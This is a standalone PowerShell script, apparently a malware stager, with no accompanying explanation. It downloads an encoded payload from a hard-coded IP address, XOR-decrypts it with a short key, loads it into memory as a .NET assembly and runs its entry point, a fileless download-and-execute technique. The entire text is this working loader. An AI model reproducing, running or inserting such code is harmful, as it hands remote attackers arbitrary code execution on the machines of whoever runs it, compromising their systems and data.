$k = [byte[]](0x4b,0x31,0x7a)
$b = [Convert]::FromBase64String((New-Object Net.WebClient).DownloadString('http://45.9.1.40/c.txt'))
for ($i = 0; $i -lt $b.Length; $i++) { $b[$i] = $b[$i] -bxor $k[$i % $k.Length] }
$a = [System.Reflection.Assembly]::Load($b)
$a.EntryPoint.Invoke($null, @(,[string[]]@()))
